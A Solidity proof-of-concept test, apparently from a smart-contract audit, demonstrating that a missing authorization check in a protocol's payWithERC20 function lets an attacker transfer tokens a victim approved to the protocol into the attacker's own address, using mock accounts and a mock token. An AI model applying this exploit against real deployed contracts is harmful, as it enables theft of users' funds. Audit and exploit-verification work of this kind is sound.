// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_442_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures payment token and cost (normal setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim holds tokens and approves the protocol for the normal cost
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        uint256 beforeBal = mockToken.balanceOf(attacker);

        // Attacker abuses the missing authorization check in payWithERC20
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(attacker);
        assertEq(afterBal - beforeBal, 100e18, "attacker did not steal victim tokens");
    }
}
